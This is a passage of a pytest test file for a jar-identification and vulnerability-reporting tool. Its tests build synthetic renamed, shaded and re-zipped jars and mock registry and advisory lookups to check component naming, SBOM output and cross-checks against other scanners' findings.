    original = CONTENTS["org/example/Lib.class"]
    # Entries are stored uncompressed, so the class bytes can be swapped in place, headers and CRC untouched.
    tampered = local.replace(original, original[:4] + b"\x00" * (len(original) - 4))
    assert tampered != local
    result, file = rezipped_scan(tmp_path, tampered, Served(RELEASE))
    assert file["published"] == "differs" and "comparison" not in file
    assert any("Lib.class" in w and "CRC" in w for w in result["warnings"])


# A Gradle build: no pom.properties. Delivered re-zipped under a scrambled name, so neither hash nor name helps.
GRADLE_RELEASE = make_zip({"META-INF/": b"", "META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n\r\n", **CONTENTS})
SCRAMBLED = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nCreated-By: repacker\r\n\r\n", **CONTENTS})
# A jar that shades org.example.Lib among its own classes; search lists it first.
UBER = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n\r\n", **CONTENTS, "org/example/uber/Main.class": b"u"})


def class_search_table(search_calls):
    def search(method, url, body):
        search_calls.append(url)
        return {"response": {"docs": [{"g": "org.example", "a": "uber", "v": "3.0"},
                                      {"g": "org.example", "a": "rezipped", "v": "3.0"}]}}
    return {"fc%3Aorg.example.Lib": search,
            "/org/example/uber/3.0/uber-3.0.jar.sha1": b"0123456789abcdef0123456789abcdef01234567",
            "/org/example/uber/3.0/uber-3.0.jar": Served(UBER),
            "/org/example/rezipped/3.0/rezipped-3.0.jar.sha1": b"0123456789abcdef0123456789abcdef01234567",
            "/org/example/rezipped/3.0/rezipped-3.0.jar": Served(GRADLE_RELEASE), **routes()}


def test_class_search_identifies_a_rebuilt_jar_by_its_contents_and_skips_wrong_candidates(tmp_path):
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"BOOT-INF/lib/qbcz-3.0.jar": SCRAMBLED}))
    calls = []
    result, _ = run(tmp_path, path, ScriptedTransport(class_search_table(calls)), class_search=True)
    (component,) = result["components"]
    assert (component["name"], component["version"], component["confidence"]) == ("org.example:rezipped", "3.0",
                                                                                   "content")
    assert component["files"][0]["published"] == "repackaged" and "org.example.Lib" in component["evidence"][0]["method"]
    assert len(calls) == 1 and "v%3A%28%223.0%22%29" in calls[0]
    assert result["unidentified"] == []


# The release with its pom.properties taken out, and the same classes republished under another groupId with
# a manifest of its own. Neither groupId is the package, so search order decides, and it lists the copy first.
STRIPPED = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nBundle-Version: 3.0\r\n\r\n", **CONTENTS})
MIRROR = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nBundle-SymbolicName: mirror\r\n\r\n",
                   "META-INF/maven/org.example.mirror/rezipped/pom.properties": POM.replace("org.example",
                                                                                            "org.example.mirror"),
                   **CONTENTS})


def test_class_search_names_the_closest_of_several_published_copies_and_keeps_the_others(tmp_path):
    record = advisory("GHSA-dddd", "CVE-2023-0004", "example:rezipped", "CRITICAL", "3.1")

    def search(method, url, body):
        return {"response": {"docs": [{"g": "org.example.mirror", "a": "rezipped", "v": "3.0"},
                                      {"g": "example", "a": "rezipped", "v": "3.0"}]}}

    def batch(method, url, body):
        return {"results": [{"vulns": [{"id": "GHSA-dddd", "modified": record["modified"]}]
                             if q["package"]["name"] == "example:rezipped" else []}
                            for q in json.loads(body)["queries"]]}
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"BOOT-INF/lib/qbcz-3.0.jar": STRIPPED}))
    table = {"fc%3Aorg.example.Lib": search,
             "/org/example/mirror/rezipped/3.0/rezipped-3.0.jar.sha1": b"0123456789abcdef0123456789abcdef01234567",
             "/org/example/mirror/rezipped/3.0/rezipped-3.0.jar": Served(MIRROR),
             "/example/rezipped/3.0/rezipped-3.0.jar.sha1": b"0123456789abcdef0123456789abcdef01234567",
             "/example/rezipped/3.0/rezipped-3.0.jar": Served(RELEASE),
             **routes(querybatch=batch, **{"/v1/vulns/": lambda m, url, b: {**RECORDS, "GHSA-dddd": record}[
                 url.rsplit("/", 1)[1]]})}
    result, _ = run(tmp_path, path, ScriptedTransport(table), class_search=True)
    (component,) = result["components"]
    assert (component["name"], component["confidence"]) == ("example:rezipped", "content")
    assert component["files"][0]["comparison"]["packaging_only"] == [
        "META-INF/maven/org.example/rezipped/pom.properties"]
    assert component["files"][0]["also_published_as"] == ["pkg:maven/org.example.mirror/rezipped@3.0"]
    assert component["vulnerabilities"] == ["CVE-2023-0004"]


def test_without_class_search_no_class_name_leaves_the_machine(tmp_path):
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"BOOT-INF/lib/qbcz-3.0.jar": SCRAMBLED}))
    calls = []
    result, _ = run(tmp_path, path, ScriptedTransport(class_search_table(calls)))
    assert calls == [] and [u["filename"] for u in result["unidentified"]] == ["qbcz-3.0.jar"]


def test_the_only_pom_properties_of_a_shading_jar_names_a_contained_library_not_the_jar(tmp_path):
    host = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n\r\n",
                     "META-INF/maven/org.example/rezipped/pom.properties": POM,
                     **{f"com/host/C{i}.class": bytes([i]) for i in range(10)},
                     "com/host/internal/example/Lib.class": CONTENTS["org/example/Lib.class"]})
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"BOOT-INF/lib/kxvw-4.1.0.jar": host}))
    table = {"/org/example/rezipped/3.0/rezipped-3.0.jar.sha1": b"0123456789abcdef0123456789abcdef01234567",
             "/org/example/rezipped/3.0/rezipped-3.0.jar": Served(RELEASE), **routes()}
    result, _ = run(tmp_path, path, ScriptedTransport(table))
    (unidentified,) = result["unidentified"]
    assert unidentified["filename"] == "kxvw-4.1.0.jar"
    assert unidentified["embedded_coordinates"] == ["org.example:rezipped:3.0"]
    (component,) = result["components"]
    assert component["contained_in"] == ["kxvw-4.1.0.jar"] and component["files"] == []


def test_a_jar_whose_packages_were_renamed_keeps_its_declared_coordinate_and_names_the_rename(tmp_path):
    fork = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n\r\n",
                     "META-INF/maven/org.example/rezipped/pom.properties": POM,
                     **{name.replace("org/example/", "cn/fork/"): data for name, data in CONTENTS.items()}})
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"BOOT-INF/lib/fork-driver-5.0.0.jar": fork}))
    table = {"/org/example/rezipped/3.0/rezipped-3.0.jar.sha1": b"0123456789abcdef0123456789abcdef01234567",
             "/org/example/rezipped/3.0/rezipped-3.0.jar": Served(RELEASE), **routes()}
    result, _ = run(tmp_path, path, ScriptedTransport(table))
    (component,) = result["components"]
    assert (component["name"], component["confidence"]) == ("org.example:rezipped", "declared")
    assert component["files"][0]["published"] == "differs"
    assert component["files"][0]["comparison"]["relocated"] == {"from": "org/example", "to": "cn/fork", "entries": 2}
    assert result["unidentified"] == []


# One file, published under two groupIds; it carries no pom.properties to say which.
TWIN = make_zip({"net/sf/json/JSONObject.class": b"\xca\xfe\xba\xbe"})
TWIN_RECORD = advisory("GHSA-cccc", "CVE-2023-0003", "net.sf.json-lib:json-lib", "HIGH", "2.5")


def twin_routes(*names, of=TWIN):
    def batch(method, url, body):
        return {"results": [{"vulns": [{"id": "GHSA-cccc", "modified": TWIN_RECORD["modified"]}]
                             if q["package"]["name"] == "net.sf.json-lib:json-lib" else []}
                            for q in json.loads(body)["queries"]]}
    hits = [{"version": {"versionKey": {"system": "MAVEN", "name": n, "version": "2.4"}, "licenses": []}}
            for n in names]
    encoded = sha1_b64(of).replace("+", "%2B").replace("/", "%2F").replace("=", "%3D")
    return {f"hash.value={encoded}": {"results": hits},
            **routes(querybatch=batch, **{"/v1/vulns/": lambda m, url, b: {**RECORDS, "GHSA-cccc": TWIN_RECORD}[
                url.rsplit("/", 1)[1]]})}


@pytest.fixture
def twin(tmp_path):
    path = tmp_path / "twin.zip"
    path.write_bytes(make_zip({"lib/json-lib-2.4.jar": TWIN}))
    return path


@pytest.mark.parametrize("filename, stated, version, found", [
    # The file name says which of the releases it came with, or its pom, and the advisory that this one is not affected.
    ("json-lib-2.4.jar", None, "2.4", []), ("json-lib-2.3.jar", None, "2.3", ["CVE-2023-0003"]),
    ("json.jar", "2.4", "2.4", []), ("json.jar", "2.3", "2.3", ["CVE-2023-0003"]),
    # Nothing says it: what holds for either is told.
    ("json.jar", None, "2.3", ["CVE-2023-0003"])])
def test_one_file_in_two_releases_of_a_project(tmp_path, filename, stated, version, found):
    jar = TWIN if stated is None else make_zip({
        "net/sf/json/JSONObject.class": b"\xca\xfe\xba\xbe", "META-INF/maven/net.sf.json-lib/json-lib/pom.properties":
        f"groupId=net.sf.json-lib\nartifactId=json-lib\nversion={stated}\n".encode()})

    def batch(method, url, body):
        return {"results": [{"vulns": [{"id": "GHSA-cccc", "modified": TWIN_RECORD["modified"]}] if q["version"] == "2.3" else []}
                            for q in json.loads(body)["queries"]]}
    answers = twin_routes(of=jar)
    listed = [{"version": {"versionKey": {"system": "MAVEN", "name": "net.sf.json-lib:json-lib", "version": v}, "licenses": []}}
              for v in ("2.3", "2.4")]
    transport = ScriptedTransport({**answers, next(iter(answers)): {"results": listed}, **routes(querybatch=batch)})
    transport.routes.update({"/v1/vulns/": lambda m, url, b: TWIN_RECORD})
    (tmp_path / "in").mkdir()
    (tmp_path / "in" / filename).write_bytes(jar)
    [component] = run(tmp_path, tmp_path / "in", transport)[0]["components"]
    assert (component["version"], component["vulnerabilities"]) == (version, found)
    [other] = component["files"][0]["also_published_as"]
    assert other == f"pkg:maven/net.sf.json-lib/json-lib@{'2.3' if version == '2.4' else '2.4'}"


def test_advisory_filed_under_the_other_coordinate_of_the_same_file_counts(tmp_path, twin):
    # Both coordinates fit the file name, so the fixed order decides: com.example.mirror before net.sf.json-lib.
    result, _ = run(tmp_path, twin, ScriptedTransport(twin_routes("net.sf.json-lib:json-lib", "com.example.mirror:json-lib")))
    [component] = result["components"]
    assert component["purl"] == "pkg:maven/com.example.mirror/json-lib@2.4"
    assert component["files"][0]["also_published_as"] == ["pkg:maven/net.sf.json-lib/json-lib@2.4"]
    assert component["vulnerabilities"] == ["CVE-2023-0003"]
    assert result["vulnerabilities"]["CVE-2023-0003"]["affects"] == {
        "pkg:maven/com.example.mirror/json-lib@2.4": {"fixed": ["2.5"], "malicious": False,
                                                      "via": "pkg:maven/net.sf.json-lib/json-lib@2.4",
                                                      "reachability": NO_APPLICATION_CODE}}
    # Whichever of the two the registry lists first, the file gets the same name and advisories.
    swapped, _ = run(tmp_path / "swapped", twin,
                     ScriptedTransport(twin_routes("com.example.mirror:json-lib", "net.sf.json-lib:json-lib")))
    assert swapped["components"] == result["components"]
    assert swapped["vulnerabilities"]["CVE-2023-0003"]["affects"] == result["vulnerabilities"]["CVE-2023-0003"]["affects"]
    out = tmp_path / "out"
    write_all(result, out)
    assert "advisory names pkg:maven/net.sf.json-lib/json-lib@2.4" in (out / "vulnerabilities.csv").read_text()
    assert {"name": "binwitness:also-published-as", "value": "pkg:maven/net.sf.json-lib/json-lib@2.4"} in \
        cyclonedx(result)["components"][0]["properties"]


def test_crosscheck_matches_a_component_named_by_its_other_coordinate(tmp_path, twin):
    result, net = run(tmp_path, twin, ScriptedTransport(twin_routes("com.example.mirror:json-lib", "net.sf.json-lib:json-lib")))
    assert result["components"][0]["name"] == "com.example.mirror:json-lib"
    other = tmp_path / "other.csv"
    other.write_text("component,version,vulnerability\nnet.sf.json-lib:json-lib,2.4,CVE-2023-0003\n"
                     "net.sf.json-lib:json-lib,2.4,CVE-2023-9004\n")   # GitHub has it, OSV does not

    def advisories(method, url, body):
        if "CVE-2023-9004" in url and "type=reviewed" in url:
            return [{"ghsa_id": "GHSA-x4", "vulnerabilities": [
                {"package": {"ecosystem": "maven", "name": "net.sf.json-lib:json-lib"},
                 "vulnerable_version_range": "< 2.5"}]}]
        return []

    github = Net(cache_dir=tmp_path / "github", transport=ScriptedTransport({"api.github.com": advisories}),
                 sleep=lambda s: None)
    report = crosscheck(result, load_other(str(other)), github)
    assert report["summary"]["findings_in_both"] == 1
    assert report["identification"]["theirs_not_ours"] == []
    assert [(x["id"], x["class"]) for x in report["only_theirs"]] == [("CVE-2023-9004", "confirmed")]


# A Gradle build (no pom.properties) and the copy a vendor renamed and re-zipped.
CODEC_CONTENTS = {"org/example/codec/Codec.class": b"\xca\xfe\xba\xbe codec", "org/example/codec/table.bin": b"\x00\x01"}
CODEC = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n\r\n", **CODEC_CONTENTS})
CODEC_COPY = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nCreated-By: repacker\r\n\r\n", **CODEC_CONTENTS})


def hash_route(data, name, version):
    encoded = sha1_b64(data).replace("+", "%2B").replace("/", "%2F").replace("=", "%3D")
    return {f"hash.value={encoded}": {"results": [{"version": {
        "versionKey": {"system": "MAVEN", "name": name, "version": version}, "licenses": ["Apache-2.0"]}}]}}


def copies_scan(tmp_path, files, table, **options):
    tmp_path.mkdir(exist_ok=True)
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip(files))
    transport = ScriptedTransport({**table, **routes()})
    result, _ = run(tmp_path, path, transport, **options)
    return result, transport


def test_a_renamed_rezipped_copy_takes_the_coordinate_of_the_identified_jar_with_the_same_entries(tmp_path):
    result, transport = copies_scan(tmp_path, {"lib/codec-1.5.jar": CODEC, "lib/frghf-1.5.jar": CODEC_COPY},
                                    hash_route(CODEC, "org.example:codec", "1.5"), class_search=True)
    (component,) = result["components"]
    assert (component["name"], component["version"]) == ("org.example:codec", "1.5")
    files = {f["filename"]: f for f in component["files"]}
    copy = files["frghf-1.5.jar"]
    assert (copy["confidence"], copy["published"]) == ("content", "repackaged")
    assert copy["same_entries_as"] == hashlib.sha1(CODEC).hexdigest() and "same_entries_as" not in files["codec-1.5.jar"]
    assert any("codec-1.5.jar in the same delivery" in e["method"] for e in component["evidence"])
    assert result["unidentified"] == [] and result["summary"]["jars"]["copies_of_identified_jars"] == 1
    # The copy needed no class search: nothing about it left the machine but its hash.
    assert not any("fc%3A" in url for _, url, _ in transport.calls)


def stated(artifact, version, under=""):
    return {f"{under}META-INF/maven/org.example/{artifact}/pom.properties": f"groupId=org.example\nartifactId={artifact}\nversion={version}\n"}


@pytest.mark.parametrize("own", [{}, stated("agent", "2.0")])
def test_libraries_kept_below_a_folder_of_a_jar_are_in_it(tmp_path, own):
    """Java agents (OpenTelemetry's inst/, Elastic's agent/, Datadog's shared/) and ehcache's private classpath hide what
    they bring from the application's class loader so."""
    jar = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n\r\n", "org/example/Agent.class": b"agent", **own,
                    **stated("json", "2.11.1", "inst/"), "inst/org/example/json/Json.classdata": b"json",
                    **stated("yaml", "1.33", "a/private classpath/"),
                    # It is what the jar itself is, or has at its top, said again.
                    **(stated("agent", "2.0", "inst/") if own else {})})
    (tmp_path / "lib").mkdir()
    (tmp_path / "lib/agent-2.0.jar").write_bytes(jar)
    result = offline_inventory(tmp_path, [tmp_path / "lib"])
    host = "pkg:maven/org.example/agent@2.0" if own else "agent-2.0.jar"
    assert {(c["name"], c["version"], tuple(c["contained_in"])) for c in result["components"]} == {
        ("org.example:json", "2.11.1", (host,)), ("org.example:yaml", "1.33", (host,)),
        *([("org.example:agent", "2.0", ())] if own else [])}
    # None of them is what the jar is, however few it has.
    assert [u["embedded_coordinates"] for u in result["unidentified"]] == (
        [] if own else [["org.example:json:2.11.1", "org.example:yaml:1.33"]])


def test_a_copy_whose_only_pom_properties_nothing_can_check_takes_the_coordinate_of_the_jar_it_copies(tmp_path):
    # It carries the pom.properties of a library shaded into it, and no registry answers for that library.
    shaded = {"META-INF/maven/org.example/inner/pom.properties": "groupId=org.example\nartifactId=inner\nversion=3.2\n"}
    copy = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nCreated-By: repacker\r\n\r\n",
                     **CODEC_CONTENTS, **shaded})
    # A file name that bears the pom.properties out keeps it.
    named = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nCreated-By: other\r\n\r\n",
                      **CODEC_CONTENTS, **shaded})
    result, _ = copies_scan(tmp_path, {"lib/codec-1.5.jar": CODEC, "lib/frghf-1.5.jar": copy, "lib/inner-3.2.jar": named},
                            hash_route(CODEC, "org.example:codec", "1.5"))
    files = {f["filename"]: (c["name"], f["confidence"]) for c in result["components"] for f in c["files"]}
    assert files["frghf-1.5.jar"] == ("org.example:codec", "content")
    assert files["inner-3.2.jar"] == ("org.example:inner", "declared")


def test_a_copy_declaring_another_release_of_the_library_it_matches_keeps_its_version(tmp_path):
    # A release that changed no class: the entries match 1.5, the pom.properties says 1.6.
    later = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nCreated-By: repacker\r\n\r\n", **CODEC_CONTENTS,
                      "META-INF/maven/org.example/codec/pom.properties":
                          "groupId=org.example\nartifactId=codec\nversion=1.6\n"})
    published = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nCreated-By: builder\r\n\r\n",
                          **CODEC_CONTENTS})
    for jars, routes in (({"lib/codec-1.5.jar": CODEC}, hash_route(CODEC, "org.example:codec", "1.5")),
                         ({"lib/codec-1.5.jar": CODEC, "lib/codec-1.6.jar": published},
                          {**hash_route(CODEC, "org.example:codec", "1.5"),
                           **hash_route(published, "org.example:codec", "1.6")})):
        where = tmp_path / str(len(jars))
        where.mkdir()
        result, _ = copies_scan(where, {**jars, "lib/frghf-1.6.jar": later}, routes)
        files = {f["filename"]: (c["name"], c["version"], f["confidence"])
                 for c in result["components"] for f in c["files"]}
        assert files["frghf-1.6.jar"] == ("org.example:codec", "1.6", "declared")


def test_a_copy_matching_releases_of_different_versions_stays_unidentified_and_names_them(tmp_path):
    older = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nImplementation-Version: 1.4\r\n\r\n",
                      **CODEC_CONTENTS})
    result, _ = copies_scan(tmp_path, {"lib/codec-1.5.jar": CODEC, "lib/codec-1.4.jar": older,
                                       "lib/frghf.jar": CODEC_COPY},
                            {**hash_route(CODEC, "org.example:codec", "1.5"),
                             **hash_route(older, "org.example:codec", "1.4")})
    (unidentified,) = result["unidentified"]
    assert unidentified["filename"] == "frghf.jar"
    assert unidentified["same_content_as"] == ["org.example:codec:1.4", "org.example:codec:1.5"]
    assert "same_content_as" in unidentified["reason"]


def test_jars_holding_only_a_license_and_a_notice_are_not_matched_as_copies(tmp_path):
    notices = {"META-INF/LICENSE.txt": "Apache License 2.0", "META-INF/NOTICE.txt": "Example project"}
    starter = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n\r\n", **notices})
    renamed = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nCreated-By: repacker\r\n\r\n", **notices})
    result, _ = copies_scan(tmp_path, {"lib/starter-web-2.0.jar": starter, "lib/vwduwhu-mail-2.0.jar": renamed},
                            hash_route(starter, "org.example:starter-web", "2.0"))
    assert [u["filename"] for u in result["unidentified"]] == ["vwduwhu-mail-2.0.jar"]
    assert "holds no code" in result["unidentified"][0]["reason"]


def test_a_jar_bundling_a_whole_library_among_more_of_its_own_is_not_that_library(tmp_path):
    host = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n\r\n",
                     "META-INF/maven/org.example/rezipped/pom.properties": POM, **CONTENTS,
                     **{f"com/host/C{i}.class": bytes([i]) for i in range(10)}})
    result, _ = copies_scan(tmp_path, {"BOOT-INF/lib/label-tags-1.0.1.jar": host},
                            {"/org/example/rezipped/3.0/rezipped-3.0.jar.sha1": b"0123456789abcdef0123456789abcdef01234567",
                             "/org/example/rezipped/3.0/rezipped-3.0.jar": Served(RELEASE)})
    (unidentified,) = result["unidentified"]
    assert unidentified["filename"] == "label-tags-1.0.1.jar"
    assert unidentified["embedded_coordinates"] == ["org.example:rezipped:3.0"]
    (component,) = result["components"]
    assert component["contained_in"] == ["label-tags-1.0.1.jar"] and component["files"] == []


SHADED_POM = "groupId=org.example\nartifactId=annotations\nversion=1.1\n"
# The release itself carries the pom.properties of a library it shades, so a renamed copy has two and
# neither matches the file name.
SHADING_ENTRIES = {"META-INF/maven/org.example/rezipped/pom.properties": POM,
                   "META-INF/maven/org.example/annotations/pom.properties": SHADED_POM,
                   **CONTENTS, "org/example/shaded/schema/Type.class": b"\xca\xfe\xba\xbe schema"}
SHADING_RELEASE = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nBundle-SymbolicName: org.example.rezipped\r\n\r\n",
                            **SHADING_ENTRIES})


def test_a_renamed_jar_with_several_pom_properties_is_the_one_whose_release_has_its_entries(tmp_path):
    renamed = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nBundle-SymbolicName: org.example.rezipped\r\n"
                                                "Created-By: repacker\r\n\r\n", **SHADING_ENTRIES})
    result, transport = copies_scan(
        tmp_path, {"BOOT-INF/lib/uhclssha-3.0.jar": renamed},
        {"/org/example/rezipped/3.0/rezipped-3.0.jar.sha1": b"0123456789abcdef0123456789abcdef01234567",
         "/org/example/rezipped/3.0/rezipped-3.0.jar": Served(SHADING_RELEASE)})
    by_name = {c["name"]: c for c in result["components"]}
    jar = by_name["org.example:rezipped"]
    assert (jar["confidence"], jar["files"][0]["published"], jar["contained_in"]) == ("content", "repackaged", [])
    assert "one of the jar's pom.properties" in jar["evidence"][0]["method"]
    assert by_name["org.example:annotations"]["contained_in"] == ["pkg:maven/org.example/rezipped@3.0"]
    assert result["unidentified"] == []
    # The manifest named the right candidate first, so the shaded library's release was never fetched.
    assert not any("/org/example/annotations/" in url for _, url, _ in transport.calls)


def test_rewritten_maven_build_metadata_counts_as_packaging(tmp_path):
    # A build that re-zips its dependencies regenerates pom.properties (a new timestamp) and may add a pom.xml.
    local = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n\r\n",
                      "META-INF/maven/org.example/rezipped/pom.properties": "#Generated by Maven\n#Tue Oct 29\n" + POM,
                      "META-INF/maven/org.example/rezipped/pom.xml": "<project/>", **CONTENTS})
    result, file = rezipped_scan(tmp_path, local, Served(RELEASE))
    assert file["published"] == "repackaged"
    assert file["comparison"]["counts"] == {"changed": 0, "added": 0, "removed": 0}
    assert "META-INF/maven/org.example/rezipped/pom.properties" in file["comparison"]["packaging_only"]


MILESTONES = "https://repo.example/milestone"


def published_on_milestones(path, data):
    return {f"{MILESTONES}/{path}.sha1": hashlib.sha1(data).hexdigest().encode()}


def test_a_release_published_only_on_another_repository(tmp_path):
    jar = make_jar("org.example", "preview", "2.0-RC1")
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"lib/preview-2.0-RC1.jar": jar}))
    table = {**published_on_milestones("org/example/preview/2.0-RC1/preview-2.0-RC1.jar", jar),
             f"{MILESTONES}/org/example/preview/2.0-RC1/preview-2.0-RC1.pom":
                 b"<project><licenses><license><name>Eclipse Public License - v 2.0</name></license></licenses></project>",
             "/systems/maven/packages/org.example%3Apreview/": {"licenses": []}, **routes()}
    central_only, _ = run(tmp_path / "a", path, ScriptedTransport(table))
    assert central_only["summary"]["jars"]["not_on_central"] == 1
    result, _ = run(tmp_path / "b", path, ScriptedTransport(table), maven_repos=(MILESTONES,))
    (component,) = result["components"]
    assert (component["confidence"], component["files"][0]["published"]) == ("exact", "identical")
    assert component["files"][0]["repository"] == MILESTONES and MILESTONES in component["evidence"][0]["method"]
    assert component["license"] == {"names": ["EPL-2.0"], "source": f"POM from {MILESTONES}", "family": "weak-copyleft"}
    assert result["summary"]["jars"]["not_on_central"] == 0


# Two jars of one project built with Gradle (no pom.properties), released on a milestone repository only. The
# logging bridge's classes live in another project's package, so only its sibling names its groupId.
CORE = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n\r\n",
                 "org/widget/core/Engine.class": b"\xca\xfe\xba\xbe engine"})
BRIDGE = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n\r\n",
                   "org/legacy/logging/LogFactory.class": b"\xca\xfe\xba\xbe bridge"})


def test_class_search_guesses_coordinates_from_the_file_name_and_from_identified_siblings(tmp_path):
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"lib/widget-core-2.0-RC1.jar": CORE, "lib/widget-logging-2.0-RC1.jar": BRIDGE}))
    table = {**published_on_milestones("org/widget/widget-core/2.0-RC1/widget-core-2.0-RC1.jar", CORE),
             **published_on_milestones("org/widget/widget-logging/2.0-RC1/widget-logging-2.0-RC1.jar", BRIDGE),
             **routes()}
    result, _ = run(tmp_path, path, ScriptedTransport(table), class_search=True, maven_repos=(MILESTONES,))
    found = {c["name"]: c for c in result["components"]}
    assert sorted(found) == ["org.widget:widget-core", "org.widget:widget-logging"]
    assert all(c["confidence"] == "exact" and c["files"][0]["repository"] == MILESTONES for c in found.values())
    assert "file name or manifest" in found["org.widget:widget-logging"]["evidence"][0]["method"]
    assert result["unidentified"] == []


def test_unidentified_jars_say_why_and_what_their_manifest_claims(tmp_path):
    titled = make_zip({"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\nImplementation-Title: Widget Toolkit\r\n"
                                               "Implementation-Version: 3.1\r\n\r\n", "w/W.class": b"\xca\xfe"})
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"lib/broken.jar": b"not a zip at all", "lib/titled.jar": titled}))
    result, _ = run(tmp_path, path, ScriptedTransport(routes()))
    reasons = {u["filename"]: (u["reason"], u["hint"]) for u in result["unidentified"]}
    assert reasons["broken.jar"] == ("not a readable zip archive (truncated, damaged or not a jar at all)", None)
    assert reasons["titled.jar"] == ("no registry has this file and the jar declares no Maven coordinates",
                                     "Widget Toolkit 3.1")


def test_a_failed_vulnerability_lookup_is_reported_not_taken_for_none(tmp_path, delivery):
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes(querybatch=(503, b""))))
    assert result["vulnerabilities"] == {}
    assert result["summary"]["incomplete"]["vulnerabilities_not_checked"] == len(result["components"])
    assert all(c["vulnerabilities_checked"] is False for c in result["components"])
    assert "INCOMPLETE" in render_summary(result)
    bom = cyclonedx(result)
    assert all({"name": "binwitness:vulnerabilities", "value": "not checked: the lookup failed"} in c["properties"]
               for c in bom["components"] if c["type"] == "library")


def test_an_empty_input_says_so(tmp_path):
    (tmp_path / "empty").mkdir()
    result = scan([tmp_path / "empty"], Net(cache_dir=tmp_path / "cache", transport=refuse), Options(),
                  log=lambda m: None)
    assert any(w.startswith("nothing to identify") for w in result["warnings"])
    summary = render_summary(result)
    assert summary.splitlines()[:2] == ["components   0", "jars         0 distinct"]


def test_sbom_lists_every_file_with_hashes_and_license_ids(tmp_path):
    relabeled = make_jar("org.example", "lib", "1.0", {"META-INF/MANIFEST.MF": "Manifest-Version: 1.0\r\n"
                                                                                "Created-By: other\r\n\r\n"})
    path = tmp_path / "delivery.zip"
    path.write_bytes(make_zip({"lib/lib-1.0.jar": PUBLISHED, "other/lib-1.0.jar": relabeled,
                               "lib/patched-2.0.jar": REBUILT, "lib/service-1.0-SNAPSHOT.jar": OWN,
                               "lib/mystery.jar": make_zip({"a.class": b"\xca\xfe", "META-INF/LICENSE": "MIT License\n"})}))
    result, _ = run(tmp_path, path, ScriptedTransport(routes()))
    bom = cyclonedx(result)
    refs = [c["bom-ref"] for c in bom["components"]]
    assert len(refs) == len(set(refs))
    lib = [c for c in bom["components"] if c.get("purl") == "pkg:maven/org.example/lib@1.0"]
    assert sorted(c["bom-ref"] for c in lib) == sorted(f"pkg:maven/org.example/lib@1.0#{hashlib.sha1(d).hexdigest()}"
                                                       for d in (PUBLISHED, relabeled))
    (critical,) = [v for v in bom["vulnerabilities"] if v["id"] == "CVE-2023-0001"]
    assert sorted(a["ref"] for a in critical["affects"]) == sorted(c["bom-ref"] for c in lib)
    by_name = {c["name"]: c for c in bom["components"]}
    assert by_name["patched"]["licenses"] == [{"license": {"id": "GPL-3.0"}}]
    assert by_name["mystery.jar"]["type"] == "file" and by_name["mystery.jar"]["licenses"] == [{"license": {"id": "MIT"}}]
    assert [h["alg"] for h in by_name["service-1.0-SNAPSHOT.jar"]["hashes"]] == ["SHA-1", "SHA-256"]
    assert bom["metadata"]["component"]["name"] == "delivery.zip"
    assert bom["metadata"]["component"]["hashes"][0]["content"] == hashlib.sha256(path.read_bytes()).hexdigest()


def test_csv_files_open_in_spreadsheets_as_utf8(tmp_path, delivery):
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes()))
    paths = write_all(result, tmp_path / "out")
    assert all(p.read_bytes().startswith(b"\xef\xbb\xbf") for p in paths if p.suffix == ".csv")


def test_crosscheck_finds_a_cve_that_osv_relates_to_an_advisory_of_the_project(tmp_path, delivery):
    result, _ = run(tmp_path, delivery, ScriptedTransport(routes()))
    other = tmp_path / "other.csv"
    other.write_text("component,version,vulnerability\norg.example:lib,1.0,CVE-2023-7001\n"
                     "org.example:lib,1.0,CVE-2023-7002\n", encoding="utf-8")
    related = {
        "GHSA-rel1": {**advisory("GHSA-rel1", "GHSA-rel1", "org.example:lib", fixed="1.1"), "aliases": [],
                      "related": ["CVE-2023-7001"]},
        "GHSA-rel2": {**advisory("GHSA-rel2", "GHSA-rel2", "org.example:lib-extras", fixed="2.0"), "aliases": [],
                      "related": ["CVE-2023-7002"]},
    }
    modules = {"org.example:lib": ["GHSA-rel1"], "org.example:lib-extras": ["GHSA-rel2"]}

    def batch(method, url, body):
        queries = json.loads(body)["queries"]
        assert all("version" not in q for q in queries)
        return {"results": [{"vulns": [{"id": i} for i in modules.get(q["package"]["name"], [])]} for q in queries]}

    transport = ScriptedTransport({
        "api.github.com": [],
